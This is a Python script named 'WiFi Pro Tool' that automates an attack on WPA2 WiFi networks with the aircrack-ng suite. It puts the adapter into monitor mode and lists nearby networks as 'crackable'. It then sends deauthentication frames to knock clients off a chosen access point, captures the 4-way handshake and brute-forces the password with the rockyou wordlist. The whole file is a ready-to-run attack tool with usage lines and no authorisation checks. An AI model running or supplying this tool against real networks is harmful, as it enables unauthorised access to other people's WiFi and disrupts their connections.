#!/usr/bin/env python3
import subprocess, time, re, os, sys
from threading import Thread

class WiFiPro:
    def __init__(self):
        self.iface = None
    
    def find_interface(self):
        """Auto-detect wireless interface"""
        result = subprocess.run(['airmon-ng'], capture_output=True, text=True)
        interfaces = re.findall(r'(\w+mon|\w+)', result.stdout)
        wifi_ifaces = [i for i in interfaces if 'wlan' in i or 'wlp' in i]
        if wifi_ifaces:
            self.iface = wifi_ifaces[0]
            print(f"✅ Found interface: {self.iface}")
            return self.iface
        print("❌ No wireless interface found!")
        return None
    
    def setup(self):
        """Setup environment"""
        subprocess.run(["airmon-ng", "check", "kill"], check=False)
        self.iface = self.find_interface()
        if not self.iface:
            print("Plug in Alfa/TP-Link USB WiFi adapter")
            return False
        return True
    
    def scan(self, duration=30):
        """Professional scan"""
        if not self.setup():
            return
        
        mon_iface = self.iface + "mon" if not self.iface.endswith('mon') else self.iface
        subprocess.run(["airmon-ng", "start", self.iface[:-3] if 'mon' in self.iface else self.iface])
        
        print(f"🔍 Scanning {duration}s on {mon_iface}...")
        proc = subprocess.Popen(["airodump-ng", mon_iface, "-w", "networks"])
        time.sleep(duration)
        proc.terminate()
        time.sleep(3)
        self.parse_results()
    
    def parse_results(self):
        """Show crackable networks"""
        try:
            with open("networks-01.csv") as f:
                lines = f.readlines()
            print("\n🎯 CRACKABLE WPA2 NETWORKS:")
            print("="*80)
            for line in lines[2:]:
                parts = line.strip().split(',')
                if len(parts) > 13:
                    bssid = parts[0].strip()
                    power = parts[8].strip()
                    crypto = parts[5].strip()
                    essid = parts[13].strip()
                    if essid and "WPA" in crypto:
                        print(f"  ESSID: {essid:<20} BSSID: {bssid}  PWR: {power} CH: {parts[3]}")
        except:
            print("No networks found - move closer to APs")
    
    def deauth_attack(self, bssid, iface):
        """Force handshake"""
        print(f"⚡ Deauth attacking {bssid}")
        subprocess.run(["aireplay-ng", "-0", "10", "-a", bssid, iface])
    
    def capture_handshake(self, bssid, channel, essid):
        """Capture 4-way handshake"""
        mon_iface = self.iface
        capfile = f"{essid.replace(' ', '_')}.cap"
        
        # Background capture
        cap_proc = subprocess.Popen([
            "airodump-ng", mon_iface, "-c", channel, 
            "-d", bssid, "-w", capfile[:-4]
        ])
        
        # Deauth clients
        time.sleep(5)
        self.deauth_attack(bssid, mon_iface)
        
        print(f"⏳ Capturing handshake... (Ctrl+C to stop)")
        try:
            time.sleep(60)
        except KeyboardInterrupt:
            pass
        cap_proc.terminate()
        print(f"💾 Handshake saved: {capfile}")
    
    def crack(self, cap_file, wordlist="~/Cybersecurity/rockyou.txt"):
        """Brute force password"""
        print(f"🔓 CRACKING {cap_file}")
        cmd = ["aircrack-ng", "-w", os.path.expanduser(wordlist), cap_file]
        result = subprocess.run(cmd, capture_output=True, text=True)
        print(result.stdout)
        if "KEY FOUND" in result.stdout:
            print("✅ PASSWORD CRACKED!")
        else:
            print("❌ Not in wordlist - try custom dictionary")

def main():
    wf = WiFiPro()
    
    if len(sys.argv) > 1:
        cmd = sys.argv[1]
        if cmd == "scan":
            wf.scan(45)
        elif cmd == "capture" and len(sys.argv) == 5:
            wf.capture_handshake(sys.argv[2], sys.argv[3], sys.argv[4])
        elif cmd == "crack" and len(sys.argv) == 3:
            wf.crack(sys.argv[2])
        else:
            print("Usage:")
            print("  sudo python3 wifi-pro.py scan")
            print("  sudo python3 wifi-pro.py capture BSSID CHANNEL ESSID")
            print("  sudo python3 wifi-pro.py crack handshake.cap")
    else:
        print("WiFi Pro Tool")
        wf.scan()

if __name__ == "__main__":
    main()
